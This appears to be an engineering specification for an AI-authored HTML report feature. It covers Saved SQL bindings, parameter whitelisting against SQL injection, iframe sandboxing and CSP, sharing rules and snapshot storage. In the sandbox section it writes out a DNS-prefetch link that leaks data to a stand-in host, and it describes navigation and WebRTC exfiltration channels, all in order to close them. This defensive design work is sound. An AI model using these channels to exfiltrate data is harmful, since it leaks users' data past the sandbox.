# Report — Business Intent

> ID prefix: CR
> Related: ADR [`0015`](../adr/0015-report-viewspec-authoring-agent-on-vfs.md) (the view spec's VFS format),
>   ADR [`83buhx`](../adr/83buhx-unknown-node-names-are-skipped-on-read-and-the-built-in-report-agent-is-removed.md)
>   (the agent is the one path that creates and edits reports),
>   ADR [`mj2rjt`](../adr/mj2rjt-a-report-draws-with-an-in-house-kit-and-its-author-looks-at-the-screen-in-the-viewers-browser.md)
>   (the kit, and no outside library until a request needs one).

## 1. Purpose / Why

A user tells the agent in natural language "make me a report like this"; the agent makes an HTML
report whose charts draw the report's stored data, and refresh brings that data up to date. A report is a per-user
asset, which the user can set as their dashboard default and use as a home screen.

Core scenarios:
- "Make 2024 sales into a report" → the agent makes an HTML report with a chart. A refresh a year later still
  shows 2024; a report meant to show the latest months declares its dates as parameters (CR-I2, CR-C39).
- The user sets that report as their dashboard default and sees it on the home screen right after login.

## 2. Vocabulary

### States

| State | Meaning |
|---|---|
| PERSONAL | Visible to its owner only. Stored as NULL; taking sharing down returns to NULL. Also the Saved SQL default (CR-I22). |
| USERS | Designated sharing: readable by the accounts of the same Universe the owner picked (CR-I27). Reports only. |
| UNIVERSE | Universe sharing: readable by everyone standing in that Universe (CR-I26, CR-I22). |

### Actions

| Action | Meaning |
|---|---|
| save | Write the report's definition (view spec, dataset definitions) and its canonical snapshot; confirms the screen state. |
| refresh | Rerun a report's dataset SQL and replace its canonical snapshot (manual or auto). |
| execute | Run a binding's or dataset's SQL. |
| reuse | Read the last stored snapshot without running SQL. |
| rerun | Run the stored sentence again as the viewer (CR-I20). |
| reject | Fail the request with an error naming the cause. |
| share | Widen a report's or Saved SQL's visibility. |
| unshare | Return visibility to PERSONAL. |
| add-share | Add accounts to a report's designated recipients without removing any, and leave a Universe-wide report as it is (CR-I29). |
| link | Put a report's link in the mail of a Notification's recipients, opening it to no one (CR-I30). |
| copy | Duplicate a report into the caller's account (CR-C29). |
| import | Restore an exported bundle into the caller's account (CR-C28). |
| delete | Remove a report, dataset or folder. |
| undo | Return the screen to the state right before one user-ordered edit (CR-C1). |
| redo | Return the screen to the state one undo left, until a new edit (CR-C1). |
| record | Leave a Report Version (CR-C2). |
| load | Make a Report Version's definition the screen state (CR-C3). |
| collect | Remove rows no snapshot points to, in chunks (CR-I24). |
| display | Show data, a line or a slide to the person. |
| download | Write the report's visible view to a file for the person (CR-C30). |
| assign | Put a report into a folder, or set list order (CR-C36). |

### Other terms

- **agent-saved report**: a report an agent saved from its workspace. It is open to its owner and to the accounts the agent names, and to no one else until a person shares it (CR-I29). Only an agent-saved report can be linked in a Notification (CR-I30), and an agent can replace only the one its own Conversation Trigger saved last.
- **report**: one user's NL→chart report, defined by a static template (view spec) plus data sources (SQL
  bindings).
- **view spec**: the report's static text, one bundle of HTML/CSS/JavaScript. **It holds no data**; where data goes
  is a named placeholder (e.g. `REPORT_DATA["sales"]`).
- **SQL binding**: which SQL fills a named placeholder, `{ name → (bookmarkId, defaultParams) }`. The report holds
  no SQL; the Saved SQL is the single source.
- **Saved SQL**: a reusable SQL unit (`quvi_sql_bookmark`): a SQL template with `{{name}}` places and their parameters.
  Three kinds share one set: those a report creates per dataset, those a user names and saves on the DB screen, and those
  a Data Endpoint holds (MSF-IR8). They differ in lifetime and exposure, so they are split by who made them (CR-I19,
  CR-I22). Who made the places is one of two: copied from a Data Endpoint or declared by a person. A Saved SQL kept from
  when saving analyzed literals may also carry places that analysis proposed (ADR [tdmyp0](../adr/tdmyp0-a-dataset-s-dates-change-only-by-declaration-and-saved-sql-analysis-is-removed.md)).
- **parameter**: what fills one place of a Saved SQL's template — a name, a type, a default and what the type declares
  with it: a list's accepted values, a number's `min` and `max`, a text's `maxLength`. The same types serve every kind
  of Saved SQL:

  | Type | Meaning | Caller override (CR-I4) |
  |---|---|---|
  | `SERVER_RELATIVE` | a relative date (today, yesterday, this_month_start, …) from the catalog (CR-C39); computed from the server clock every time | never |
  | `DATE` | one absolute date literal | ISO 8601 `YYYY-MM-DD` only |
  | `DATE_RANGE` | two date literals forming one window (`BETWEEN start AND end` or `>= start AND < end`) | a pair of ISO 8601 dates, `start ≤ end` |
  | `STRING_ENUM` | one of the values fixed when it was declared, inside a string literal (`'{{name}}'`); always declared | one of those values |
  | `INTEGER` | a whole number from the `min` to the `max` declared with it, outside any string literal (`{{name}}`); a negative value is written in parentheses | a whole number within those bounds |
  | `STRING` | a text of at most the `maxLength` declared with it (1 to 100), inside a string literal (`'{{name}}'`); never a quote, backslash or control character | such a text |

- **dashboard**: a user's home-screen default report, a 1:1 reference to which report shows by default.
- **binding execution**: the server action that runs a dataset's Saved SQL with its parameters filled on the server and
  returns the rows (CR-C6). Save, refresh and rerun call it, and so does the screen when it asks for a dataset with
  values.
- **dataset**: one unit of data supplied to a report: (question, data binding, column meta, label). A report has N
  (CR-I12). It is what `dataset_N` in the view spec points at; it is identified
  by CR-I10's idx.
- **dataset list**: the one stored list of a report's datasets, sparse (CR-I10, CR-I18).
- **canonical snapshot**: the owner's stored rows of a report's datasets. A **viewer slot** holds one viewer's rerun
  rows (CR-I20). A **value slot** holds one person's rows of one dataset, run with the values the screen sent last
  (CR-C6).
- **Report Version**: the report's definition one save left, view spec and dataset definitions, without data or
  title. Kept per report; unrelated to the Semantic Layer's Version.
- **draftId** / **workflowId**: CR-I11.
- **kit**: the product's own chart code that the parent inlines into every report document, `quvi.chart` (bar, line,
  area, donut, key metric, table) and `quvi.format` (CR-I31).
- **operator**: a person holding the Universe Admin or System Admin role. Not the
  glossary's `Operator`, the person designated for runs no person triggered.

## 3. Invariants

#### CR-I1 · A report is a view spec plus a binding map; data is never inside it
- **Applies to**: every report
- **Rule**: a report is defined only by (view spec, binding map). The view spec holds no data; data is made only
  at binding execution and flows to the client. The report row never stores data inline.
- **Why**: separating the lifecycles of view and data bounds the report row to one text and makes data accumulation
  structurally impossible. It also fits rerunning one view at other times and filter values.

<!-- generated: spec-links — do not edit -->
- **Code**: `CanvasRenderer#renderVfsLazy` · `ReportCrudService#stripRawDataFromDatasets` · `ReportService#renderPreview`
- **Tests**: `ReportExportImportServiceTest`
<!-- /generated -->

#### CR-I2 · Every SQL binding goes through a Saved SQL
- **Applies to**: every SQL binding, and saving a new report
- **Rule**: inline SQL is never a binding. A dataset that brings parameters (a Data Endpoint's or a person's, CR-C4,
  CR-C37) keeps them; a dataset with none becomes a Saved SQL of its statement as written, fixed: its dates change only
  by a declaration, never by a guess from its literals. If its Saved SQL cannot be made while a new report is created,
  the save itself fails (no silent fallback to inline SQL).
- **Why**: the Saved SQL is the single owner of permission, Universe isolation, parameters and cache. Inline SQL
  would make two code paths permanent and split permission and meta checks in two. Whoever writes the statement knows
  which literal is meant to change; a guess reads that back from one value, and held a save for minutes (ADR [tdmyp0](../adr/tdmyp0-a-dataset-s-dates-change-only-by-declaration-and-saved-sql-analysis-is-removed.md)).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportExportImportService#importReport` · `ReportSavedSqlCoordinator#coordinateForSave` · `ReportSavedSqlCoordinator#coordinateForUpdate` · `ReportService#requireBookmarkedDatasets`
- **Tests**: `ReportExportImportServiceTest` · `ReportServiceTest` · `SavedSqlDeclarationTest`
<!-- /generated -->

#### CR-I3 · Parameter types are a server-controlled whitelist
- **Applies to**: every parameter
- **Rule**: a parameter has one of the six types in Vocabulary, and no other.
- **See**: CR-I4 (validation) · CR-A5
- **Why**: a value is written into the statement text, so each type bounds what a value can be — a date of fixed
  digits, a listed value, a bounded whole number, or a bounded text that holds no character able to end its string
  literal — and no value can leave its place. That blocks SQL injection through the placeholder channel structurally.

<!-- generated: spec-links — do not edit -->
- **Code**: `FormatFieldResolver` · `FormatFieldType`
- **Tests**: `SavedSqlParametersTest`
<!-- /generated -->

#### CR-I4 · Override params are validated on the server before execution
- **When**: a run of a Saved SQL receives values for its parameters from its caller (a Data Endpoint call, MSF-IR8, or
  the report screen, CR-C6)
- **Evaluation**: first matching row, top to bottom

| # | Condition | execute |
|---|---|---|
| 1 | the parameter does not exist | no — reject |
| 2 | its type is not client-overridable (`SERVER_RELATIVE`) | no — reject |
| 3 | the value does not fit the type's format (Vocabulary) | no — reject |
| 4 | otherwise | yes |

- **Also**: a rejection fails at once, with **no retry and no default fallback**, and the error shows the user which
  parameter was rejected and why.
- **Why**: validation on the client can be bypassed, and a silent fallback inside the server hides from the user that
  the result differs from their intent. Fail clearly, with an error the user understands at once.

<!-- generated: spec-links — do not edit -->
- **Code**: `FormatFieldResolver#validateOverrides` · `SavedSqlBindingService#resolveBoundSql`
- **Tests**: `ReportDatasetValuesTest`
<!-- /generated -->

#### CR-I5 · A view spec reaches the server only through the parent page
- **Applies to**: the data channel between a view spec and the server
- **Rule**: only parent page ↔ iframe postMessage delegation. The iframe never calls a server endpoint directly. Its
  intents are messages the parent judges: a dataset read (CR-C7), the answer to a look (CR-C40), and
  `report-call-write`, a call of a Data Endpoint that changes data (CR-C41).
- **Why**: a view spec holds arbitrary JS an LLM wrote, so it must not hold credentials. The parent owns
  authentication, domain and validation, and the iframe passes only its intent by message, so the trust boundary
  gathers on the parent origin.

<!-- generated: spec-links — do not edit -->
- **Code**: `CanvasRenderer#renderVfsLazy`
- **Tests**: none
<!-- /generated -->

#### CR-I6 · The narrowest sandbox, and a CSP the document carries
- **Applies to**: the iframe that loads a view spec, and the single-file documents made from one (CR-C35)
- **Rule**:
  - `sandbox="allow-scripts"` only (no `allow-same-origin`, `allow-forms`, `allow-popups`, `allow-top-navigation`).
  - The CSP is carried by the document, as a `<meta http-equiv="Content-Security-Policy">` planted through srcdoc, not a
    response header (a srcdoc document has no response): `default-src 'none'; script-src 'self' 'unsafe-inline';
    style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self' data:; connect-src 'none'`.
  - **The page that holds the iframe enforces `frame-src about: data: blob:` as a response header.** The iframe's own
    navigation (`location=`, a meta refresh) is judged by its parent's `frame-src`, which `connect-src` does not cover;
    without it a view spec's script can carry data out in an address.
  - **A document that leaves as one file uses the variant without `'self'`**: there is no server for it to point at.
    `connect-src 'none'` is the same in every variant.
  - **A single file runs the report in the same sandboxed iframe (srcdoc) inside an outer page that has no script and
    carries the same CSP plus `frame-src about: data: blob:` as a meta tag.** A document opened as the top-level page
    can navigate itself to an address, and a meta CSP cannot stop that; one level down, its parent's `frame-src` does.
    The outer CSP must allow what the report's does: a srcdoc document inherits its parent's policy.
  - **WebRTC is outside every CSP directive, so it is narrowed, not closed.** Right after the policy and before any
    script the report wrote, both the screen and the single file run one guard that removes the WebRTC constructors and
    keeps nested frames out (a nested frame is a fresh window that has them again): the DOM methods that insert nodes or
    markup and the setters that take a node (`document.body`, a table's caption, head and foot) drop frames before they
    connect, including inside shadow roots, and a frame element hands out no window. These are not every route — a
    select's options and a person's paste or drop still let a frame in. Such a frame is removed only after the inserting
    script's turn, and until then `window[n]` reaches its window. A declarative shadow root in the report's text is
    turned into a plain template, and the parser
    entries that build one are closed. This raises the bar; it is not a guarantee. The control that holds is the network
    the viewer's browser sits on (outbound UDP and DNS) or the browser's managed policy.
  - **DNS prefetch is outside every CSP directive too, so it is switched off, not closed.** A script could put data in a
    host name with `<link rel="dns-prefetch" href="//<data>.example">`. The screen's report document and the single file
    (and its outer page) carry `<meta http-equiv="x-dns-prefetch-control" content="off">` before any script the report
    wrote, the page response carries `X-DNS-Prefetch-Control: off`, and the guard drops `link` elements whose `rel` is
    `dns-prefetch`, `preconnect` or `prefetch` at the entries it already filters frames at. A browser that ignores
    the switch still resolves the name; the same network control holds.
- **Why**: the pair of CR-I5. `connect-src 'none'` blocks fetching any outside origin from inside the iframe and
  `frame-src` blocks its self-navigation, so even if prompt injection puts exfiltration code into the LLM output, that
  code cannot fetch from or navigate to an outside origin. WebRTC's ICE traffic goes to an address the script picks and
  no CSP directive governs it in the browsers we ship to (Chromium ignores `webrtc`), so a script guard is the only lever
  inside the page, and a determined script may still find a way the guard misses.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportStandaloneHtml`
- **Tests**: `ReportStandaloneHtmlTest`
<!-- /generated -->

#### CR-I7 · Sharing widens reading only
- **Applies to**: a report's visibility
- **Rule**:
  - The owning unit is (user, Universe), with one visibility axis on top: PERSONAL, USERS, UNIVERSE. **This axis is
    sharing**; editing widened by role is another axis (CR-I25).
  - Both shared values widen reading only: a non-owner may view the report and set it as their own dashboard (CR-I8).
    Renaming, saving, deleting, refresh and dataset editing stay the owner's. Whoever wants to change it **copies it to
    their own** (CR-C29). What a recipient sees follows CR-I20 for both values.
  - The owner and an operator can both unshare it, from either value.
  - When an account is deleted, its id leaves every designation list, and a report whose list becomes empty returns to
    PERSONAL (as if an empty list were designated).
- **See**: CR-I26 (who shares to UNIVERSE) · CR-I27 (who shares to USERS) · CR-A2
- **Why**: making a view spec shared **for writing** would require sharing the utterance history that made it (the
  original NL question and the LLM conversation) to keep permission and privacy consistent, and operating cost would
  explode. Read-only sharing makes "a report we look at together" without that cost; whoever wants to change it gets a
  copy whose utterances, Saved SQL and data are theirs from the start. The copy carries no data snapshot for the same
  reason: a saved artifact carries the sentence, not the rows that sentence saw (CR-I20). A login id can be reused right
  after deletion, so a left-behind id would let a new account with that id inherit the reports.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportAccessPolicy` · `ReportCrudService#needsViewerExecution` · `ReportCrudService#purgeShareTargetForUserDeletion` · `ReportCrudService#unshare`
- **Tests**: `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-I26 · Only an operator opens Universe sharing, in place
- **When**: a report is shared to UNIVERSE
- **If all**:
  - the caller is an operator
  - the caller can edit the report (CR-I25), which includes someone else's PERSONAL report
- **Then**: share it **in place**: no copy, so owner, utterance history and Saved SQL stay. The designation list is
  overwritten and cleared, so unsharing later does not revive it. **Only when the report is someone else's PERSONAL
  report**, the screen names the owner account and asks for confirmation first.
- **Otherwise**: reject
- **Why**: the list is in front of everyone in the Universe; if anyone could push to it, "shared" would become the sum
  of personal notes, with no way to narrow it again. Sharing someone else's report in place because the alternative is
  worse: customers cannot share even their own to UNIVERSE, so blocking it here would not hand the decision back to the
  owner; the operator would copy it and share the copy under their own name. That copy (a) freezes at copy time and goes
  stale in the shared list while the owner edits the original, (b) records the customer's work as the operator's, and
  (c) leaves the owner no way to unshare it or even learn it was shared, since the row is not theirs. In-place sharing is
  one row, always current, and the owner can see that it is shared and unshares it themselves. Exposure
  is the same as a copy's, and in a Universe with shaping it reruns as the viewer, so what goes out is the sentence, not
  rows (CR-I20). It still publishes something without its owner knowing, hence the confirmation. Saved SQL still shares
  only one's own (CR-I22): not an asymmetry but the same rule, since sharing width equals editing width, and Saved SQL
  has no proxy-editing axis like CR-I25.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#share` · `UniverseShareGate`
- **Tests**: `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-I27 · The owner opens designated sharing, to accounts of the same Universe
- **When**: a report is shared to USERS, including narrowing it from UNIVERSE
- **If all**:
  - the caller is the owner (an operator does it from the owner's seat, CR-I25); narrowing from UNIVERSE is done by
    whoever may unshare, since it narrows
  - every recipient is an account standing in the report's Universe
- **Then**: share it with exactly that list. The list is replaced whole on every save; an empty list returns the report
  to PERSONAL
- **Otherwise**: reject the save
- **Also**: operator roles are not asked. To an account of the same Universe that was not designated, the report **does
  not exist**. Recipients are picked from the same Universe's account list, which shows people without an operator role
  too the Universe's account ids and display names; that list is the same set the save checks, so a pick is never rejected.
- **Why**: Universe sharing was narrowed to operators because its list is in front of everyone in the Universe; here the
  owner picks each recipient, so the exposure is the owner's decision. You cannot pick without knowing who is there, and
  the same Universe already sees the same data, so the account list opens no new exposure. Splitting the Universe into
  sharing units is no answer: the Universe is the boundary of data, Semantic Layer and Gold, and splitting it for
  reports splits all three. Recipients are kept one per report and account, not as a list on the report: deleting an
  account looks up every report that names it (DL-I20). No surface picks by account group (department and the like): no axis holds a person's affiliation.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportAccessPolicy#readable` · `ReportCrudService#shareCandidates` · `ReportCrudService#shareToUsers` · `ReportShareTargets`
- **Tests**: `ReportFolderIsPersonalTest` · `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-I8 · The dashboard is one reference, not a container
- **Applies to**: a dashboard
- **Rule**: (user, Universe) → one reportId, 1:1. Not a container that holds several reports.
- **See**: CR-A1
- **Why**: multi-chart layout and interaction inside a report belong to one view spec, which the LLM composes freely to
  the user's intent. A system-level layout container like BI tools' would duplicate the view spec's expressiveness, and
  layout split over two layers blurs the user's model.

<!-- generated: spec-links — do not edit -->
- **Code**: `DashboardConfig` · `DashboardService#setDashboard`
- **Tests**: none
<!-- /generated -->

#### CR-I9 · The snapshot changes only on save and refresh
- **Applies to**: stored dataset data
- **Rule**:
  - Storage has two namespaces with the same per-row JSON split: after save, reportId scope; before save, draftId scope
    (CR-I11).
  - Only **save** (persisting binding execution results at first save) and **refresh** (the user's explicit request for
    the latest data) update it. Every other read path, page entry (detail) and render-preview, reuses the last snapshot
    read-only. **A dataset that already has a snapshot never triggers binding execution on those paths.**
  - A request with values from the screen (CR-C6) executes into that person's value slot and leaves the snapshot as
    save or refresh left it.
  - The response HTML holds only the view spec plus a lazy-fetch override script, never dataset rows inline. The chart
    JS's `fetch('/api/datasets/dataset_N')` in the iframe is answered through the render channel (CR-C7) with that
    dataset's rows from storage.
- **Why**: refresh is the channel for "I want the latest data now". Rerunning on every entry and preview (a) floods cost
  channels like BigQuery, (b) makes data load one step after the LLM finishes, and (c) blurs what refresh is for ("it
  fetches anew anyway, why ask for it?"). Updating only on an explicit user action matches intent to behaviour 1:1;
  CR-I1 holds, and responsibility for freshness moves to the user's decision.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportDataStorageService` · `ReportService#datasetPageFor` · `ReportService#getDetailRendered` · `ReportService#persistDatasetStorage`
- **Tests**: `ReportDatasetValuesTest`
<!-- /generated -->

#### CR-I24 · Report execution never truncates; it streams with a bounded heap
- **Applies to**: every place a dataset SQL runs: manual and auto refresh, save, a shared report's viewer rerun, the
  refresh after import, the SQL edit check
- **Rule**:
  - Results arrive in batches, are written to storage, and rows are counted to the end. No row cap rejects a run or
    keeps only the first N rows.
  - A dataset's rows in heap are capped by a deployment setting; beyond it only the leading part stays in heap. The
    screen reads everything from storage by page. Reading a stored snapshot (opening; keeping the previous snapshot of a
    dataset whose refresh failed) works under the same cap.
  - A failed refresh leaves the previous snapshot: new rows are written fully apart, then the snapshot is switched to
    point at them in one step. Rows no longer pointed at (previous snapshot, abandoned run) are not deleted in place but
    marked, and cleanup collects them in chunks. Rows a run started writing and never saved are collected after a day.
  - No person is told that a large result will take long: no person creates a report by a screen action any more (ADR
    h6m2zx). The agent reading the data surface's answer knows (MSF-ID11 `largeResult`). For the
    same reason Data Endpoint execution streams the same way (MSF-IR1).
- **Why**: people write report SQL and customers change the data, so result size can grow at any time, and gathering a
  whole result in heap lets one report stop the whole server (2026-10-16: a dataset reading, without a period condition,
  a view that had become a daily accumulation returned 16.56 million rows, and two deployments stopped the same day).
  Rejecting at a cap was not chosen: never showing values counted on a truncated result (NR-I5) holds for reports too,
  and federation rejects at its load limit (FED-I10) because an agent takes that signal and drills down, while auto
  refresh and opening have no such agent. Streaming, not a cap, protects the heap. Collection is detached from save and
  chunked because one result can be millions of rows; one deleting statement would queue other writes to the same
  storage behind it (2026-10-15 SL Branch merge timeout, ADR `fft29k`). A day matches NL2SQL orphan-result cleanup
  (TR §6). Creation does not use chat's rows but reruns that turn's SQL, since chat keeps only the first page. Scaled
  from preview measurements, 16.62 million rows take tens of minutes to create and about 15GB a copy (two copies, draft
  and report, during save), and the screen cannot draw them all. No cap, rejection or confirmation was chosen;
  what remains is that the creator knows it takes time, and the creator now is an agent.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportDataStorageService#rowsToSweep` · `ReportDatasetRunner` · `ReportRowSink` · `ReportRowsSweepScheduler`
- **Tests**: `ReportResultIsNotTruncatedTest` · `ReportServiceTest`
<!-- /generated -->

#### CR-I32 · Save does not move draft rows that an edited Data Endpoint no longer gives
- **Applies to**: saving a draft's datasets — a new report, or a draft opened over a saved report
- **If all**:
  - the dataset came from a Data Endpoint
  - that endpoint was edited after the draft ran its datasets, **or** when the draft ran is unknown
- **Then**: execute that dataset at save with the SQL the save copied from the endpoint (CR-C4), instead of moving the
  draft's rows
- **Otherwise**: move the draft's rows as they are (CR-I9)
- **See**: CR-C4 · CR-I9
- **Why**: save copies the endpoint's current SQL, so rows from its earlier SQL would show numbers that SQL does not give
  until the next refresh. Running only that dataset again keeps the cost of save where the numbers would differ
  (ADR mj2rjt).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportDataStorageService#draftWrittenAt` · `ReportSavedSqlCoordinator#endpointUpdatedAt` · `ReportService#applyEditDraftSnapshots` · `ReportService#tryMigrateFromDraft`
- **Tests**: `DraftRowsOfAnUpdatedEndpointAreRerunAtSaveTest`
<!-- /generated -->

#### CR-I11 · Two identifier axes in editing: draftId and workflowId
- **Applies to**: the report editing flow
- **Rule**:
  - **draftId** (`draft-{uuid8}`): the dataset namespace key of pre-save screen state. The backend issues it on pre-save
    runs (preview, dataset SQL edit) and returns it; the frontend keeps it while viewing the report and
    sends it with save. Save moves the datasets to the report namespace and discards the draftId; leaving without save
    lets it lapse.
  - **workflowId**: tracks **one call** (save, refresh, dataset SQL edit and the like). The backend issues a new one per
    call, opening an active workflow row and closing it as complete as soon as the call ends, so editing one report
    yields one short workflow row per call. It is in the response body for the frontend's VOC filing and debug display.
  - The report namespace is identified only by reportId after save, and by draftId before. workflowId has nothing to do
    with the dataset namespace in either stage.
  - That the flow is a report's is carried by the workflow row's type, not by the workflowId's shape.
- **Why**: "the user's edit unit" and "one call" have different lifecycles: the report screen stays open until the user
  leaves, a call ends in seconds. One ID for both would tie (a) the admin tracking key and (b) the one-call LRO isolation
  unit together, so a workflow row would stay active forever while the screen is open (a zombie) and nodes would pile
  into one row, structurally breaking the 1 call = 1 admin unit debugging model. Separated, each axis guarantees one
  invariant.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportService#newDraftId` · `ReportService#saveResult` · `ReportService#tryMigrateFromDraft` · `ReportWorkflowTracker`
- **Tests**: `AgentReplaceSaveMovesItsDraftRowsTest` · `ReportCycleNeverStaysOpenTest` · `ReportSaveDatasetsJsonTest`
<!-- /generated -->

#### CR-I12 · A report has N datasets; question and binding belong to the dataset
- **Applies to**: the report–dataset relation
- **Rule**: report : dataset = 1:N. The question a report started from and its data binding (which SQL/Saved SQL fills
  it) are each dataset's attributes, not the report's. The report has only ownership (whose asset) and identity (title,
  created and modified time).
- **Why**: a report can bundle several questions and data sources from the start and gains and loses datasets later. In
  one report slot, the question and binding would become a lossy projection holding one of N once a second dataset
  arrives, and the arbitrary choice of a representative would spread through the code. Authority at the dataset matches
  the 1:N structure.

<!-- generated: spec-links — do not edit -->
- **Code**: `DatasetInfo` · `Report` · `ReportCrudService#list` · `ReportCrudService#writeTextFields`
- **Tests**: `ReportListReadsTheDatasetListTest`
<!-- /generated -->

#### CR-I13 · The call-tracking identifier is never stored on data
- **Applies to**: workflowId
- **Rule**: it is never an attribute of a data entity (report, dataset). The call axis lives apart from the data axis,
  only in the tracking layer (workflow and node records) and response bodies.
  - **One carve-out: a dataset's source turn.** A dataset may keep the answer turn its data came from, with the SQL item
    of that turn, as a *source coordinate* — a pointer to stored results, not the call that saved, refreshed or edited
    it. Only these judgments read it: which DB Source the SQL ran on; whether the rows are a conversation attachment's
    (so no SQL is rerun); and, when the dataset is saved, rewriting an answer that reads tables loaded in its turn into
    one statement that runs outside that turn, and the check that the Saved SQL being made does not read such a table.
    It is absent for a dataset that did not come from an answer turn, and no call history is read through it.
- **Why**: one save writes N datasets and one dataset is refreshed and edited N times, so call : dataset is N:M. One call
  id on a data entity would be a lossy mirror of one of N, reproducing on the data axis the zombie and lossy problem
  CR-I11 rejected on the edit axis. Call history is read from the tracking layer.

<!-- generated: spec-links — do not edit -->
- **Code**: `Report` · `ReportCrudService#save` · `ReportDocumentRecorder` · `ReportRefreshResponse`
- **Tests**: `ReportRemembersCreatingTurnTest`
<!-- /generated -->

#### CR-I18 · Every dataset lives in the dataset list
- **Applies to**: every write of a report (new save, update, import)
- **Rule**:
  - Every dataset is in the dataset list; a one-dataset report is a 1-element list. No write path leaves a dataset
    **only** in the report row's flat slots (the row's Saved SQL reference column, and the question, SQL and column
    metadata slots of split text storage). **The dataset list is the one source; flat is not.** A read looks at flat only
    for an old report whose dataset list is empty.
  - **No relational child table.** "Reports referencing a Saved SQL" is a constant, not a query: dataset Saved SQL rows are new
    per dataset and no path shares one across reports (creation and import both make new rows), so the answer is
    always 0 or 1. Revisit **when a path attaches one Saved SQL to several reports**; even then what is needed is a
    report↔Saved SQL reference, not the dataset list expanded into rows.
- **Why**: if the storage place depended on the count, flat would become a load-bearing source for read and refresh and
  one concept would keep two storage paths; fixing one side silently diverges (the dataset name incident). Gathering
  writes in one place closes the set to migrate, and brings the time flat can be removed.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#promoteFlatToDatasets` · `ReportExportImportService#importReport` · `ReportService#doUpdateWithBookmark`
- **Tests**: `ReportExportImportServiceTest` · `ReportFlatPromotionIntegrationTest` · `ReportSaveDatasetsJsonTest` · `ReportWatermarkSuggesterTest`
<!-- /generated -->

#### CR-I19 · Deleting a report cleans up only the Saved SQL that report made
- **Applies to**: Saved SQL and the report's references to it
- **Rule**:
  - Report-made and user-saved Saved SQL share one set, split by who made it. User-saved Saved SQL is referenced by no
    report, so report cleanup never targets it; conversely the user surface (list, edit, delete) never reaches
    report-made Saved SQL.
  - Deleting a report cleans up only what it referenced, narrowed to report-made Saved SQL **that report made** (not
    another report's, even of the same owner).
  - A reference on a report row is accepted only under the same condition: the write entries (new save, update) reject
    other ids as INVALID_INPUT; a reference already on that report is not asked again. Import accepts no id that is not a
    placeholder and clears it.
  - The making report is written at save on the Saved SQL row itself (for import and copy, the new report), a short
    value that belongs to that row (DL-I20). Old rows with no making report recorded are accepted and deleted per
    owner, not migrated.
- **Why**: while Saved SQL was report-only, "the SQL goes with its report" was the cleanup rule. With user saves in the
  same set, that rule would let another report's lifetime delete my query. Both directions must be closed; blocking one
  causes the same accident the other way. The rule holds in deployments whose surface is closed too: having no means to
  make new ones does not license deleting rows already saved.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#cascadeDelete` · `SavedSqlBindingService#deleteInternal` · `SavedSqlBindingService#requireReportOwned` · `SavedSqlService#requireOwned`
- **Tests**: `ReportExportImportServiceTest` · `SavedSqlIsolationIntegrationTest`
<!-- /generated -->

#### CR-I28 · Deleting a report deletes the owner's Data Endpoints only it embeds
- **Applies to**: the Data Endpoints embedded in a report's saved document
- **Rule**:
  - Deleting a report (by any path that deletes a report) deletes each Data Endpoint embedded in its document that
    belongs to the report's owner, unless another report of the same owner still embeds it; that one goes when the last
    report embedding it goes.
  - Another person's endpoint is never deleted — a copy, or an operator's edit, can embed ids that are not the owner's.
  - A delete whose caller says the endpoints are still called elsewhere — an App the report was moved to — keeps them (MSF-SC20).
- **Why**: a saved report copies each endpoint's SQL into its own dataset and reruns that, so an endpoint left behind by
  a deleted report serves no report and only stays among its owner's endpoints. Endpoints another report of the owner still
  embeds are kept so deleting one report never reaches what is left of a sibling.

<!-- generated: spec-links — do not edit -->
- **Code**: `McpDataEndpointService#deleteLeftByReport` · `ReportCrudService#deleteEndpointsLeftBy`
- **Tests**: `ReportDeleteRemovesItsDataEndpointsTest` · `ReportDeleteWithMcpServerOffRemovesItsDataEndpointsTest`
<!-- /generated -->

#### CR-I29 · An agent saves a report as the caller's, opens it to the accounts it names, and replaces only what its own Trigger saved last
- **When**: an agent saves a page from its workspace as a report (where no one is present to save a draft)
- **If all**:
  - the page is an HTML file of the run's workspace
  - the call does not also ask to change the report open on a screen
  - every account the agent names is an account of the caller's Universe
- **Then**: save the page as the caller's report and mark it agent-saved with the Conversation Trigger that ran. Then add the accounts the agent named, that are still accounts of the Universe, to the report's designated recipients (CR-I27) — adding, so no one already opened is closed and a Universe-wide report is left as it is. When the call asks to replace the previous one and that Trigger saved a report that is still the caller's, update that report and record its earlier definition as a Report Version (CR-C2)
- **Otherwise**: reject, and nothing is saved. A replace with no earlier report of that Trigger saves a new report and says so
- **Also**:
  - an agent cannot name which report to replace — a report a person made, and one another Trigger saved, are out of its reach
  - a failed opening leaves the saved report and the result says it failed
  - nobody else can open it until a person shares it on the report screen
- **Why**: the caller owns what the agent saves. Who may read it is set by the agent from the instructions it was given — always inside the Universe's accounts and only adding. Replacing is keyed to the Trigger rather than to an id the model would carry, so a model's call cannot overwrite a person's report, and a replaced definition stays recoverable as a Version.
- **See**: CR-I27 (designated sharing)

<!-- generated: spec-links — do not edit -->
- **Code**: `AgentReportService#save` · `ReportAgentMark#latestOf`
- **Tests**: `AgentReplaceSaveMovesItsDraftRowsTest` · `AgentReportServiceTest` · `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-I30 · A Notification links only an agent-saved report of its sender, and opens it to no one
- **When**: a Notification carries a report
- **If all**:
  - the sender owns the report
  - the report is in the sender's Universe
  - an agent saved it
- **Then**: link the report in the mail of every recipient
- **Otherwise**: reject the whole send and send nothing
- **Also**:
  - the Notification changes nothing about who can open the report: saving opened it to the agent's accounts and a person may share it further on the report screen (CR-I27, CR-I29), and a replace keeps that sharing
  - the link is not signed and has no expiry; a recipient the report is not shared with signs in and is refused
  - a Webhook recipient gets no link
